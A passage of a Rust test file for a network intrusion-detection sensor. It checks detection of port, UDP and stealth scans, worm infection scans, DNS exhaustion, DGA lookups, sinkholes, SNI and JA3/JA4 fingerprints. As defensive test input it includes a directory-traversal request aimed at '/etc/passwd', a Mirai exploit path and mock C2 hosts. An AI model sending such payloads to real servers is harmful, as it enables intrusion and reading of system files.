    }
    let tick = eth(&ipv4(17, "203.0.113.9", "192.0.2.2", &udp(1, 2, &[0u8; 8])), 0x0800, None);
    h.feed(&tick, 22, 0, 14);
    let scans: Vec<_> = h.events().into_iter().filter(|e| e.info.contains("potential port scanning")).collect();
    assert_eq!(scans.len(), 1, "once per (scanner, target) per window: {scans:?}");
    assert_eq!(scans[0].trail, "203.0.113.9");
}

#[test]
fn a_torrent_client_is_not_a_port_scanner() {
    // many peers behind one address, all on high ports. The controls: a service among them (also after the
    // threshold), a scan inside the network, and one that comes from outside
    let scans = |src: &str, dst: &str, ports: &[u16]| {
        let mut h = Harness::with_options(&[], HarnessOptions::heuristics());
        for (i, port) in ports.iter().enumerate() {
            let packet = eth(&ipv4(6, src, dst, &tcp(40000 + i as u16, *port, 0x02, b"")), 0x0800, None);
            h.feed(&packet, i as u64, 0, 14);
        }
        h.feed(&eth(&ipv4(17, src, "192.0.2.2", &udp(1, 2, &[0u8; 8])), 0x0800, None), 40, 0, 14);
        h.events().into_iter().filter(|e| e.info.contains("potential port scanning")).count()
    };
    let high: Vec<u16> = (0..20).map(|i| 20000 + 137 * i).collect();
    let late: Vec<u16> = high.iter().copied().chain([22]).collect();
    assert_eq!(scans("192.168.1.5", "203.0.113.9", &high), 0);
    assert_eq!(scans("192.168.1.5", "203.0.113.9", &late), 1);
    assert_eq!(scans("192.168.1.5", "192.168.1.9", &high), 1);
    assert_eq!(scans("203.0.113.9", "192.168.1.5", &high), 1);
}

#[test]
fn stealth_scans_are_detected_and_ack_is_not() {
    for (flags, name, expected) in [(0x00u8, "NULL", 1usize), (0x01, "FIN", 1), (0x29, "XMAS", 1), (0x10, "ACK", 0)] {
        let mut h = Harness::with_options(&[], HarnessOptions::heuristics());
        for i in 0..20u16 {
            let packet =
                eth(&ipv4(6, "203.0.113.9", "198.51.100.7", &tcp(40000 + i, 1000 + i, flags, b"")), 0x0800, None);
            h.feed(&packet, i as u64, 0, 14);
        }
        let tick = eth(&ipv4(17, "203.0.113.9", "192.0.2.2", &udp(1, 2, &[0u8; 8])), 0x0800, None);
        h.feed(&tick, 22, 0, 14);
        let scans = h.events().into_iter().filter(|e| e.info.contains("potential port scanning")).count();
        assert_eq!(scans, expected, "{name} scan");
    }
}

#[test]
fn udp_scan_is_detected_and_benign_udp_is_not() {
    let mut h = Harness::with_options(&[], HarnessOptions::heuristics());
    for i in 0..20u16 {
        let packet = eth(&ipv4(17, "203.0.113.9", "198.51.100.7", &udp(40000 + i, 1000 + i, &[0u8; 8])), 0x0800, None);
        h.feed(&packet, i as u64, 0, 14);
    }
    let tick = eth(&ipv4(17, "203.0.113.9", "192.0.2.2", &udp(1, 2, &[0u8; 8])), 0x0800, None);
    h.feed(&tick, 25, 0, 14);
    let scans = h.events().into_iter().filter(|e| e.info.contains("potential udp scanning")).count();
    assert_eq!(scans, 1);

    // QUIC-like: one port to many hosts must stay clean
    let mut h = Harness::with_options(&[], HarnessOptions::heuristics());
    for i in 0..40u16 {
        let packet =
            eth(&ipv4(17, "203.0.113.9", &format!("198.51.100.{}", i % 50), &udp(40000, 443, &[0u8; 8])), 0x0800, None);
        h.feed(&packet, 0, i as u32, 14);
    }
    let tick = eth(&ipv4(17, "203.0.113.9", "192.0.2.2", &udp(1, 2, &[0u8; 8])), 0x0800, None);
    h.feed(&tick, 25, 0, 14);
    assert!(h.events().is_empty(), "benign UDP must not false-positive: {:?}", h.events());
}

/// A source port of 53 is what firewalls let out; a UDP scan from it is still a scan.
#[test]
fn udp_scan_from_source_port_53_is_detected() {
    let mut h = Harness::with_options(&[], HarnessOptions::heuristics());
    for i in 0..20u16 {
        let packet = ipv4(17, "203.0.113.9", "198.51.100.7", &udp(53, 1000 + i, &[0u8; 8]));
        h.feed_ip(&packet, i as u64);
    }
    h.feed_ip(&ipv4(17, "203.0.113.9", "192.0.2.2", &udp(1, 2, &[0u8; 8])), 25);
    let scans = h.events().into_iter().filter(|e| e.info.contains("potential udp scanning")).count();
    assert_eq!(scans, 1, "{:?}", h.events());

    // A resolver's FORMERR (no question) answers to many client ports are still replies, not a scan.
    let mut h = Harness::with_options(&[], HarnessOptions::heuristics());
    let formerr = [0, 1, 0x81, 0x83, 0, 0, 0, 0, 0, 0, 0, 0];
    for i in 0..20u16 {
        let packet = ipv4(17, "8.8.8.8", "10.0.0.5", &udp(53, 40000 + i, &formerr));
        h.feed_ip(&packet, i as u64);
    }
    h.feed_ip(&ipv4(17, "203.0.113.9", "192.0.2.2", &udp(1, 2, &[0u8; 8])), 25);
    assert!(!h.events().iter().any(|e| e.info.contains("potential udp scanning")), "{:?}", h.events());
}

/// A BitTorrent client announcing to a UDP tracker asks from a new local port each time; the
/// tracker's replies then reach 20 of the client's ports. On a live network every tracker was
/// reported as UDP-scanning the client (471 events in three hours). Replies are not probes; the
/// same tracker sweeping ports that never asked must still be one.
#[test]
fn tracker_replies_are_not_a_udp_scan() {
    let client = "192.168.0.117";
    let tracker = "45.137.199.107";
    let mut h = Harness::with_options(&[], HarnessOptions::heuristics());
    for i in 0..20u16 {
        let ask = eth(&ipv4(17, client, tracker, &udp(40000 + i * 97, 6969, &[0u8; 16])), 0x0800, None);
        let answer = eth(&ipv4(17, tracker, client, &udp(6969, 40000 + i * 97, &[0u8; 16])), 0x0800, None);
        h.feed(&ask, i as u64, 0, 14);
        h.feed(&answer, i as u64, 5000, 14);
    }
    let tick = eth(&ipv4(17, "203.0.113.9", "192.0.2.2", &udp(1, 2, &[0u8; 8])), 0x0800, None);
    h.feed(&tick, 25, 0, 14);
    let scans: Vec<_> = h.events().into_iter().filter(|e| e.info.contains("potential udp scanning")).collect();
    assert!(scans.is_empty(), "replies to the client's own requests are not a scan: {scans:?}");

    // the control: the same tracker hitting 20 ports that never sent it anything
    for i in 0..20u16 {
        let probe = eth(&ipv4(17, tracker, client, &udp(6969, 1000 + i, &[0u8; 16])), 0x0800, None);
        h.feed(&probe, 30 + i as u64, 0, 14);
    }
    h.feed(&tick, 60, 0, 14);
    let scans = h.events().into_iter().filter(|e| e.info.contains("potential udp scanning")).count();
    assert_eq!(scans, 1, "unsolicited datagrams to many ports are still a UDP scan");
}

#[test]
fn infection_scan_is_detected() {
    let mut h = Harness::with_options(&[], HarnessOptions::heuristics());
    for i in 0..40u16 {
        let packet = ipv4(6, "10.0.0.5", &format!("10.9.9.{i}"), &tcp(53000 + i, 445, 0x02, b""));
        h.feed_ip(&packet, 1);
    }
    h.feed_ip(&ipv4(17, "10.0.0.5", "192.0.2.3", &udp(1, 2, b"flush")), 3);
    let events: Vec<_> = h.events().into_iter().filter(|e| e.trail_type == "PORT").collect();
    assert_eq!(events.len(), 1, "{events:?}");
    assert_eq!(events[0].trail, "445");
    assert!(events[0].info.contains("potential infection"));
}

/// Judged against the busiest /16 alone, a worm in another network segment was never reported.
#[test]
fn an_infection_outside_the_busiest_network_is_detected() {
    let infected = |worm: &str, targets: &str, others: u16| {
        let mut h = Harness::with_options(&[], HarnessOptions::heuristics());
        for i in 0..others {
            h.feed_ip(&ipv4(6, &format!("10.1.0.{i}"), "9.9.9.9", &tcp(50000, 443, 0x02, b"")), 1);
        }
        for i in 0..40u16 {
            h.feed_ip(&ipv4(6, worm, &format!("{targets}{i}"), &tcp(53000 + i, 445, 0x02, b"")), 1);
        }
        h.feed_ip(&ipv4(17, "192.0.2.3", "10.1.0.5", &udp(1, 2, b"flush")), 3);
        h.events().iter().filter(|e| e.trail_type == "PORT").count()
    };
    assert_eq!((infected("10.1.0.5", "203.0.113.", 100), infected("10.2.0.5", "203.0.113.", 100)), (1, 1));
    assert_eq!(infected("198.51.100.5", "203.0.113.", 100), 0, "somebody else's scan");
    assert_eq!(infected("198.51.100.5", "10.1.0.", 0), 0, "a scan of ours on a quiet network");
}

#[test]
fn web_scan_suppressed_internally_but_flagged_externally() {
    // internal -> internal must be suppressed
    let mut h = Harness::with_options(&[], HarnessOptions::heuristics());
    for i in 0..14u16 {
        let payload = http_get(&format!("/scan{i}/x"), Some("webscan.example"), "curl/8");
        h.feed_ip(&ipv4(6, "172.21.0.1", "172.21.0.4", &tcp(52000 + i, 80, 0x18, &payload)), 1);
    }
    h.feed_ip(&ipv4(17, "172.21.0.1", "192.0.2.4", &udp(1, 2, b"flush")), 3);
    assert!(
        h.events().iter().all(|e| !e.info.contains("web scanning")),
        "internal<->internal web scan must be suppressed: {:?}",
        h.events()
    );

    // external -> internal must fire
    let mut h = Harness::with_options(&[], HarnessOptions::heuristics());
    for i in 0..14u16 {
        let payload = http_get(&format!("/scan{i}/x"), Some("webscan.example"), "curl/8");
        h.feed_ip(&ipv4(6, "203.0.113.7", "172.21.0.4", &tcp(52000 + i, 80, 0x18, &payload)), 1);
    }
    h.feed_ip(&ipv4(17, "203.0.113.7", "192.0.2.4", &udp(1, 2, b"flush")), 3);
    let events: Vec<_> = h.events().into_iter().filter(|e| e.trail_type == "PATH").collect();
    assert_eq!(events.len(), 1, "{events:?}");
    assert_eq!(events[0].dst_ip, "172.21.0.4");
    // the paths tried, first-seen order, not a bare `*` (#18247)
    let expected: Vec<String> = (0..11).map(|i| format!("/scan{i}")).collect();
    assert_eq!(events[0].trail, expected.join(", "));
}

#[test]
fn disabled_heuristics_mute_only_the_named_one() {
    let mut h = Harness::with_options(
        &[],
        HarnessOptions {
            use_heuristics: true,
            check_host_domains: true,
            check_missing_host: false,
            extra: vec!["DISABLED_HEURISTICS port_scanning, dns_exhaustion".to_string()],
        },
    );
    for i in 0..20u16 {
        let packet = ipv4(6, "203.0.113.9", "198.51.100.7", &tcp(40000 + i, 1000 + i, 0x02, b""));
        h.feed_ip(&packet, i as u64);
    }
    h.feed_ip(&ipv4(17, "203.0.113.9", "192.0.2.2", &udp(1, 2, &[0u8; 8])), 25);
    assert!(h.events().iter().all(|e| !e.info.contains("port scanning")), "{:?}", h.events());
}

#[test]
fn a_long_label_alone_is_not_reported() {
    // long_domain was removed: on live traffic its events were CDN and device-telemetry hashes
    // (a2z.com, aws.dev, max.com, googleapis.com), one zone exemption at a time.
    let mut h = Harness::with_options(&[], HarnessOptions::heuristics());
    let long = "8b3db54c02e5305c2f4ba9cac0b1c3eb8c85f8d8a8f703f7fb1e4767f67d70b";
    h.feed_ip(&ipv4(17, "10.0.0.5", "8.8.8.8", &udp(40000, 53, &dns(&format!("{long}.example.top")))), 1);
    assert!(h.events().is_empty(), "{:?}", h.events());
}

#[test]
fn dns_exhaustion_fires_once_over_threshold() {
    let mut h = Harness::with_options(
        &[],
        HarnessOptions { use_heuristics: true, check_host_domains: true, check_missing_host: false, extra: vec![] },
    );
    // DNS_EXHAUSTION_THRESHOLD is 1000, so drive it with 1002 distinct subdomains
    for i in 0..1002u32 {
        let name = format!("s{i}.tunnel-test.com");
        h.feed_ip(&ipv4(17, "10.0.0.5", "8.8.8.8", &udp(40000, 53, &dns(&name))), 1 + i as u64 % 30);
    }
    let events: Vec<_> = h.events().into_iter().filter(|e| e.info.contains("dns exhaustion")).collect();
    assert_eq!(events.len(), 1, "exactly one exhaustion alert: {}", events.len());
    assert!(events[0].trail.ends_with(".tunnel-test.com"), "{:?}", events[0].trail);
}

#[test]
fn nxdomain_flood_and_dga_labels() {
    let mut h = Harness::with_options(&[], HarnessOptions::heuristics());
    let nx = |name: &str| dns_query(name, 1, 1, 0x8083);
    for i in 0..25u16 {
        h.feed_ip(
            &ipv4(17, "8.8.8.8", "203.0.113.5", &udp(53, 40000 + i, &nx(&format!("nx{i}.dgaparent.com")))),
            1 + i as u64,
        );
    }
    let events: Vec<_> = h.events().into_iter().filter(|e| e.info.contains("excessive no such domain")).collect();
    assert_eq!(events.len(), 1, "{events:?}");
    assert!(events[0].trail.ends_with(").dgaparent.com"), "{:?}", events[0].trail);

    let mut h = Harness::with_options(&[], HarnessOptions::heuristics());
    // AD set, as a DNSSEC-validating resolver answers: the same verdict
    let nx_ad = dns_query("xkqwzlvbnmfghjd.com", 1, 1, 0x80a3);
    h.feed_ip(&ipv4(17, "8.8.8.8", "203.0.113.5", &udp(53, 40001, &nx_ad)), 1);
    h.feed_ip(&ipv4(17, "8.8.8.8", "203.0.113.5", &udp(53, 40002, &nx("google.com"))), 2);
    let events: Vec<_> = h.events().into_iter().filter(|e| e.info.contains("no such domain (suspicious)")).collect();
    assert_eq!(events.len(), 1, "only the DGA-looking label trips: {events:?}");
    assert_eq!(events[0].trail, "(xkqwzlvbnmfghjd).com");
}

#[test]
fn dns_response_sinkhole_and_parking() {
    let mut h = Harness::with_options(
        &[
            ("198.51.100.90", "sinkhole testsink (malware)", "(static)"),
            ("198.51.100.91", "parking site (suspicious)", "(static)"),
        ],
        HarnessOptions::heuristics(),
    );
    let response = |name: &str, answer: &str, compressed: bool| {
        let mut out = Vec::new();
        out.extend_from_slice(&0x1337u16.to_be_bytes());
        out.extend_from_slice(&0x8080u16.to_be_bytes());
        out.extend_from_slice(&1u16.to_be_bytes());
        out.extend_from_slice(&1u16.to_be_bytes());
        out.extend_from_slice(&[0, 0, 0, 0]);
        for label in name.split('.') {
            out.push(label.len() as u8);
            out.extend_from_slice(label.as_bytes());
        }
        out.push(0);
        out.extend_from_slice(&[0, 1, 0, 1]);
        if compressed {
            out.extend_from_slice(&[0xc0, 0x0c]);
        } else {
            for label in name.split('.') {
                out.push(label.len() as u8);
                out.extend_from_slice(label.as_bytes());
            }
            out.push(0);
        }
        out.extend_from_slice(&[0, 1, 0, 1, 0, 0, 0, 60, 0, 4]);
        out.extend_from_slice(&maltrail_sensor::addr::addr_to_int(answer).unwrap().to_be_bytes());
        out
    };
    h.feed_ip(&ipv4(17, "8.8.8.8", "10.0.0.5", &udp(53, 50010, &response("sinkholed.com", "198.51.100.90", true))), 1);
    h.feed_ip(&ipv4(17, "8.8.8.8", "10.0.0.5", &udp(53, 50011, &response("parked.com", "198.51.100.91", false))), 2);
    let infos: Vec<String> = h.events().into_iter().map(|e| e.info).collect();
    assert!(infos.iter().any(|i| i.contains("sinkholed by testsink")), "{infos:?}");
    assert!(infos.iter().any(|i| i.contains("parked site")), "{infos:?}");
}

/// Of several addresses in an answer only the first one was looked at, and never an IPv6 one.
#[test]
fn a_sinkhole_among_the_addresses_is_the_clients_event() {
    let events = |addrs: &[[u8; 4]], v6: bool| {
        let list = [
            ("198.51.100.90", "sinkhole testsink (malware)", "(static)"),
            ("2001:db8::90", "sinkhole testsink (malware)", "(static)"),
            ("198.51.100.92", "emotet (malware)", "(static)"),
        ];
        let mut h = Harness::with_options(&list, HarnessOptions::heuristics());
        let mut packet = answer("gone.org", 0, addrs);
        if v6 {
            let mut dns = packet[28..].to_vec();
            dns[7] += 1;
            dns.extend_from_slice(&[0xc0, 0x0c, 0, 28, 0, 1, 0, 0, 0, 60, 0, 16]);
            dns.extend_from_slice(&[0x20, 1, 0x0d, 0xb8, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0x90]);
            packet = ipv4(17, "192.0.2.53", "10.0.0.5", &udp(53, 40000, &dns));
        }
        h.feed_ip(&packet, 1);
        h.events().into_iter().map(|e| (e.src_ip, e.dst_ip, e.dst_port, e.info)).collect::<Vec<_>>()
    };
    let row = |src: &str, dst: &str| {
        (src.to_string(), dst.to_string(), "53".to_string(), "sinkholed by testsink (malware)".to_string())
    };
    let want = vec![row("10.0.0.5", "192.0.2.53")];
    let (fine, sinkhole) = ([93, 184, 216, 34], [198, 51, 100, 90]);
    assert_eq!(events(&[sinkhole], false), want);
    assert_eq!(events(&[fine, sinkhole], false), want);
    assert_eq!(events(&[fine], true), want);
    // a malware server is reported when somebody connects to it
    assert_eq!(events(&[[198, 51, 100, 92]], false), []);
}

#[test]
fn log_throttling_collapses_repeats_within_a_bucket() {
    let mut h = trails(&[("evil.com", MALWARE.0, MALWARE.1)]);
    // Same second, distinct source ports -> the burst filter does not apply, but the
    // (ip, trail) throttle does.
    for i in 0..10u16 {
        h.feed_ip(&ipv4(17, "10.0.0.5", "8.8.8.8", &udp(40000 + i, 53, &dns("evil.com"))), 5);
    }
    let events = h.events();
    assert_eq!(events.len(), 2, "first event opens the bucket, the second registers it: {events:?}");
}

// --- SNI ------------------------------------------------------------------------

#[test]
fn tls_sni_is_checked_when_enabled() {
    let mut h = Harness::with_options(
        &[("tls-evil.example", MALWARE.0, "(static)")],
        HarnessOptions { use_heuristics: true, check_host_domains: true, check_missing_host: false, extra: vec![] },
    );
    let hello = maltrail_sensor::protocols::tls::build_client_hello("tls-evil.example", true);
    h.feed_ip(&ipv4(6, "10.0.0.5", "203.0.113.30", &tcp(50400, 443, 0x18, &hello)), 1);
    assert_eq!(h.trails(), vec!["tls-evil.example"]);
}

#[test]
fn tls_sni_is_ignored_when_disabled() {
    let mut h = Harness::with_options(
        &[("tls-evil.example", MALWARE.0, "(static)")],
        HarnessOptions { extra: vec!["CHECK_TLS_SNI false".to_string()], ..HarnessOptions::heuristics() },
    );
    let hello = maltrail_sensor::protocols::tls::build_client_hello("tls-evil.example", true);
    h.feed_ip(&ipv4(6, "10.0.0.5", "203.0.113.30", &tcp(50400, 443, 0x18, &hello)), 1);
    assert!(h.events().is_empty(), "CHECK_TLS_SNI false: {:?}", h.events());
}

// --- TLS client fingerprints (JA3 / JA4) ----------------------------------------
//
// The digests below are the JA3/JA4 of `build_client_hello("evil.com")`, cross-checked against
// `core/tls_intel.py:parse_client_hello()` (see the vector test in protocols/tls.rs). That hello
// has no signature algorithms, so JA4's last part hashes the bare extension list: "" here, whose
// SHA-256 starts e3b0c44298fc. It used to hash "_", which no other JA4 implementation does.

#[test]
fn a_listed_ja3_client_fingerprint_fires() {
    let mut h = trails(&[("1e7c622032b0cb79401b0f7be3793a1a", "malware", "abuse.ch")]);
    let hello = maltrail_sensor::protocols::tls::build_client_hello("evil.com", true);
    h.feed_ip(&ipv4(6, "10.0.0.5", "203.0.113.30", &tcp(50400, 443, 0x18, &hello)), 1);
    assert_eq!(h.trails(), vec!["1e7c622032b0cb79401b0f7be3793a1a"]);
    assert_eq!(h.events()[0].trail_type, "JA3");
    assert_eq!(h.events()[0].info, "malware");
}

#[test]
fn malware_coming_in_is_not_reported_malware_going_out_is() {
    // An outsider requesting an emotet path from our web server, naming a C2 in Host, or connecting with a
    // tofsee JA3 is a scanner or a bot knocking - not an infection here. The same indicators leaving are.
    let listed = [
        ("1e7c622032b0cb79401b0f7be3793a1a", "tofsee (malware)", "abuse.ch"),
        ("shop.example/wp-emotet.php", "emotet (malware)", "(static)"),
        ("evil-c2.com", "asyncrat (malware)", "(static)"),
        ("shop.example/admin.php", "attacker panel (suspicious)", "(static)"),
    ];
    let hello = maltrail_sensor::protocols::tls::build_client_hello("evil.com", true);
    let traffic = |client: &str, server: &str| {
        let mut h = Harness::with_options(&listed, HarnessOptions::heuristics());
        h.feed_ip(&ipv4(6, client, server, &tcp(50400, 443, 0x18, &hello)), 1);
        for (path, host) in [("/wp-emotet.php", "shop.example"), ("/", "evil-c2.com"), ("/admin.php", "shop.example")] {
            h.feed_ip(&ipv4(6, client, server, &tcp(50401, 80, 0x18, &http_get(path, Some(host), "curl/8"))), 2);
        }
        let traversal = http_get("/download?file=../../../../etc/passwd", Some("shop.example"), "curl/8");
        h.feed_ip(&ipv4(6, client, server, &tcp(50402, 80, 0x18, &traversal)), 3);
        let mut infos: Vec<String> = h.events().into_iter().map(|e| e.info).collect();
        infos.sort();
        infos
    };
    let out = traffic("10.0.0.5", "203.0.113.30");
    assert_eq!(out.iter().filter(|i| i.contains("malware")).count(), 3, "going out, all three are reported: {out:?}");
    let inbound = traffic("203.0.113.30", "10.0.0.5");
    assert!(!inbound.iter().any(|i| i.contains("malware")), "coming in: {inbound:?}");
    assert!(inbound.iter().any(|i| i.contains("attacker panel")), "a non-malware listing still reported: {inbound:?}");
    assert!(
        inbound.iter().any(|i| i.contains("directory traversal")),
        "an attack on the server still reported: {inbound:?}"
    );
}

/// One listed request, after the client's SYN. `before` is what connected earlier: (source, destination).
fn listed_request(own: &[&str], before: &[(&str, &str)], client: &str, server: &str) -> usize {
    use maltrail_sensor::addr::Ip;
    let addr = |s: &str| match s.parse().unwrap() {
        std::net::IpAddr::V4(v) => Ip::V4(v.into()),
        std::net::IpAddr::V6(v) => Ip::V6(v.into()),
    };
    let packet = |src: &str, dst: &str, segment: &[u8]| {
        if src.contains(':') {
            ipv6(6, src, dst, segment)
        } else {
            ipv4(6, src, dst, segment)
        }
    };
    let mut h = Harness::with_options(
        &[("/ctrlt/deviceupgrade_1", "elf mirai (malware)", "(static)")],
        HarnessOptions::heuristics(),
    );
    h.state.shared = std::sync::Arc::new(maltrail_sensor::state::Shared {
        own: own.iter().map(|a| addr(a)).collect(),
        ..Default::default()
    });
    for (src, dst) in before.iter().chain([&(client, server)]) {
        h.feed_ip(&packet(src, dst, &tcp(50000, 80, 0x02, b"")), 1);
    }
    let request = http_get("/ctrlt/deviceupgrade_1", Some("host.example"), "curl/8");
    h.feed_ip(&packet(client, server, &tcp(50000, 80, 0x18, &request)), 2);
    h.events().iter().filter(|e| e.info.contains("mirai")).count()
}

/// A visitor alone on a quiet server was the only source in the scan window, so its network was learned as
/// ours, and every router exploit it tried was reported as an infection here.
#[test]
fn a_visitors_own_network_is_not_ours() {
    assert_eq!(listed_request(&[], &[], "198.51.100.9", "192.168.0.200"), 0, "a server in private space");
    assert_eq!(listed_request(&["203.0.113.7"], &[], "198.51.100.9", "203.0.113.7"), 0, "a VPS that watches itself");
    let site = [("203.0.113.7", "9.9.9.9"), ("203.0.113.8", "9.9.9.9")];
    assert_eq!(listed_request(&[], &site, "198.51.100.9", "203.0.113.7"), 0, "a site with public addresses");
    // the same requests going out
    assert_eq!(listed_request(&[], &[], "192.168.0.200", "198.51.100.9"), 1);
    assert_eq!(listed_request(&["203.0.113.7"], &[], "203.0.113.7", "198.51.100.9"), 1);
    assert_eq!(listed_request(&[], &site, "203.0.113.7", "198.51.100.9"), 1);
}

#[test]
fn ipv6_hosts_are_ours_or_not_like_ipv4_ones() {
    let site = [("2001:db8:1:2::7", "2606:4700::1"), ("2001:db8:1:3::8", "2606:4700::1"), ("10.0.0.5", "9.9.9.9")];
    assert_eq!(listed_request(&[], &site, "2a00:1450:4001::9", "2001:db8:1:2::7"), 0, "a visitor to our /48");
    assert_eq!(listed_request(&[], &site, "2001:db8:1:2::7", "2a00:1450:4001::9"), 1);
    assert_eq!(listed_request(&[], &[], "2a00:1450:4001::9", "fd00::7"), 0, "a visitor to a unique local address");

    // a timer inside the network is not a beacon, one out of it is
    let beacons = |dst: &str| {
        let mut h = Harness::with_options(&[], HarnessOptions::heuristics());
        for i in 0..12u64 {
            h.feed_ip(&ipv6(6, "fd00::5", dst, &tcp(50000, 443, 0x02, b"")), 1000 + 30 * i);
        }
        h.events().len()
    };
    assert_eq!((beacons("fd00::1"), beacons("fe80::1"), beacons("2a00:1450:4001::9")), (0, 0, 1));
}

#[test]
fn a_ja4_trail_matches_when_no_ja3_is_listed() {
    let mut h = trails(&[("t12d010100_0f2cb44170f4_e3b0c44298fc", "potential malware site", "(custom)")]);
    let hello = maltrail_sensor::protocols::tls::build_client_hello("evil.com", true);
    h.feed_ip(&ipv4(6, "10.0.0.5", "203.0.113.30", &tcp(50401, 443, 0x18, &hello)), 1);
    assert_eq!(h.trails(), vec!["t12d010100_0f2cb44170f4_e3b0c44298fc"]);
    assert_eq!(h.events()[0].trail_type, "JA4");
}

/// QUIC ClientHellos were never fingerprinted - only their SNI was read - so no JA3/JA4 trail
/// ever matched HTTP/3. Values from the Python reference (core/quic_sni.py decrypts,
/// core/tls_intel.py fingerprints with transport 'q'), which agrees with Wireshark on 974 real
/// captures apart from Wireshark labelling QUIC 'u' where the JA4 spec says 'q'.
#[test]
fn a_quic_client_hello_is_fingerprinted() {
    let corpus = std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("tests/corpus");
    for (trail, kind) in [("1e7c622032b0cb79401b0f7be3793a1a", "JA3"), ("q12d010100_0f2cb44170f4_e3b0c44298fc", "JA4")]
    {
        let mut h = trails(&[(trail, "malware", "(static)")]);
        h.replay(&corpus.join("quic_sni.pcap"), false);
        assert_eq!(h.trails(), vec![trail], "{kind}");
        assert_eq!((h.events()[0].trail_type.as_str(), h.events()[0].proto.as_str()), (kind, "UDP"));
    }
}

/// A QUIC ClientHello split across two Initials is fingerprinted once whole, not from the first
/// Initial's fragment. Expected values: the Python reference over the CRYPTO frames of both
/// Initials merged by offset (each Initial alone fingerprints differently, e.g. JA3
/// ea1e247991e541e39bf918cb7cfa5139, with no SNI in it).
#[test]
fn a_quic_client_hello_split_across_initials_is_fingerprinted_whole() {
    let pcap = std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("tests/corpus/quic_sni_split.pcap");
    for (trail, kind) in [
        ("a89bab8eb05fa15a7ac7b256b0257612", "JA3"),
        ("q12d010200_0f2cb44170f4_4298e3b3ed58", "JA4"),
        ("ea1e247991e541e39bf918cb7cfa5139", ""),
    ] {
        let mut h = trails(&[(trail, "malware", "(static)")]);
        h.replay(&pcap, false);
        if kind.is_empty() {
            assert!(h.events().is_empty(), "a fragment was fingerprinted: {:?}", h.trails());
        } else {
            assert_eq!(h.trails(), vec![trail], "{kind}");
            assert_eq!(h.events()[0].trail_type, kind);
        }
    }
}

#[test]
fn an_unlisted_client_fingerprint_is_silent() {
    // The same hello against a trail set that lists neither hash: no event, and the SNI of the
    // very same hello is what carries the detection instead (or nothing does).
    let mut h = trails(&[("unrelated.example", MALWARE.0, MALWARE.1)]);
    let hello = maltrail_sensor::protocols::tls::build_client_hello("clean.example.org", true);
    h.feed_ip(&ipv4(6, "10.0.0.5", "203.0.113.30", &tcp(50402, 443, 0x18, &hello)), 1);
    assert!(h.events().is_empty(), "{:?}", h.events());
}

/// The result-cache counters must actually reach the metrics registry.
///
/// They were incremented on the packet path and then hard-coded to zero in `MetricsSlot::snapshot`,
/// so `maltrail_cache_hits_total` / `_misses_total` exported 0 forever — a metric that is always
/// zero is worse than no metric, because it reads as "no cache pressure".
#[test]
fn result_cache_counters_are_published() {
    let mut h = trails(&[("evil.com", MALWARE.0, MALWARE.1)]);
    // Three sightings of one clean domain. With the doorkeeper admission filter the first is a
    // miss that only records a fingerprint, the second is a miss that ADMITS it to the cache, and
    // the third hits — so two misses then a hit is the correct sequence, not miss-then-hit.
    for i in 0..3 {
        h.feed_ip(&ipv4(17, "10.0.0.5", "8.8.8.8", &udp(40000 + i, 53, &dns("cache-probe.example.org"))), 1 + i as u64);
    }
    let m = h.state.metrics;
    assert!(m.cache_misses > 0, "a fresh domain must record a cache miss (got {})", m.cache_misses);
    assert!(m.cache_hits > 0, "a repeated domain must record a cache hit (got {})", m.cache_hits);

    // ... and survive the publish/snapshot round trip the metrics endpoint reads through.
    let slot = maltrail_sensor::metrics::MetricsSlot::default();
    slot.publish(&m);
    let round_tripped = slot.snapshot();
    assert_eq!(round_tripped.cache_hits, m.cache_hits, "cache_hits lost in publish/snapshot");
    assert_eq!(round_tripped.cache_misses, m.cache_misses, "cache_misses lost in publish/snapshot");
}

/// Concurrent first write to the daily event log must not lose or corrupt records.
///
/// Every worker owns its own `EventSink`. The log file was previously created with an
/// `exists()`-then-`File::create` sequence, so at a day boundary two workers could both find it
/// missing and the second `File::create` would TRUNCATE what the first had already written. It is
/// now a single atomic `create(true).append(true)` open.
///
/// Barrier-synchronised so the sinks genuinely race on the first write, which is the only moment
/// the bug was reachable.
#[test]
fn concurrent_sinks_racing_the_first_write_lose_nothing() {
    use std::sync::{Arc, Barrier};

    let dir = std::env::temp_dir().join(format!("mt-log-race-{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).unwrap();

    const SINKS: usize = 32;
    const PER_SINK: usize = 25;
    let barrier = Arc::new(Barrier::new(SINKS));
    let mut handles = Vec::new();
    for worker in 0..SINKS {
        let barrier = barrier.clone();
        let dir = dir.clone();
        handles.push(std::thread::spawn(move || {
            let mut h = Harness::with_log_dir(&dir, &[("evil.com", MALWARE.0, MALWARE.1)]);
            barrier.wait(); // every sink opens the (missing) log at the same instant
            for i in 0..PER_SINK {
                // Distinct source AND destination per event: the throttle keys on (ip, trail) for
                // both endpoints, so a shared resolver address would suppress most of these and the
                // test would measure throttling instead of the write race.
                h.feed_ip(
                    &ipv4(
                        17,
                        &format!("10.0.{worker}.{i}"),
                        &format!("203.0.{worker}.{i}"),
                        &udp(40000 + i as u16, 53, &dns("evil.com")),
                    ),
                    1_700_000_000,
                );
            }
        }));
    }
    for h in handles {
        h.join().expect("worker thread");
    }

    let mut lines = 0usize;
    for entry in std::fs::read_dir(&dir).unwrap().filter_map(|e| e.ok()) {
        let path = entry.path();
        if path.extension().map(|e| e == "log").unwrap_or(false)
            && path.file_name().map(|n| n != "error.log").unwrap_or(false)
        {
            let text = std::fs::read_to_string(&path).unwrap();
            for line in text.lines() {
                assert!(line.starts_with('"'), "a record was split or interleaved: {line:?}");
                assert!(line.contains("evil.com"), "corrupted record: {line:?}");
                lines += 1;
            }
        }
    }
    // Throttling admits a bounded number per (ip, trail); every source here is distinct, so nothing
    // should be suppressed and nothing may be lost to a truncating create.
    assert_eq!(lines, SINKS * PER_SINK, "records lost or duplicated under a concurrent first write");
    let _ = std::fs::remove_dir_all(&dir);
}

// --- dns tunneling ---
//
// The bar is a conjunction on purpose. Measured against 4,300 synthetic reputation and blocklist
// queries - antivirus hash lookups, DNSBL, CDN and object-store names - this reported none of them
// and reported the one real tunnel in the same capture exactly once.

fn tunnel_query(h: &mut Harness, host: &str, name: &str, sec: u64) {
    h.feed_ip(&ipv4(17, host, "10.0.0.1", &udp(40000, 53, &dns(name))), sec);
}

/// base32-ish, never repeated - what an encoder emits
